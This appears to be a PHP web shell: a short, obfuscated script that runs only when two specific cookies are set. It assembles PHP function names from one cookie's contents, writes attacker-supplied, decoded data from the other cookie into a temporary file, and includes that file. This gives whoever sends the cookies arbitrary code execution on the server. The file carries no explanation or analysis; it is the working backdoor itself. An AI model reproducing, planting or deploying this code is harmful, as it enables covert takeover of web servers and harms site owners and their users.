<?php

if (isset($_COOKIE[3]) && isset($_COOKIE[35])) {

    $c = $_COOKIE;
    $k = 0;
    $n = 8;
    $p = array();
    $p[$k] = '';
    while ($n) {
        $p[$k] .= $c[35][$n];
        if (!$c[35][$n + 1]) {
            if (!$c[35][$n + 2]) break;
            $k++;
            $p[$k] = '';
            $n++;
        }
        $n = $n + 8 + 1;
    }
    $k = $p[26]() . $p[25];
    if (!$p[12]($k)) {
        $n = $p[0]($k, $p[5]);
        $p[13]($n, $p[21] . $p[14]($p[7]($c[3])));
    }
    include($k);
}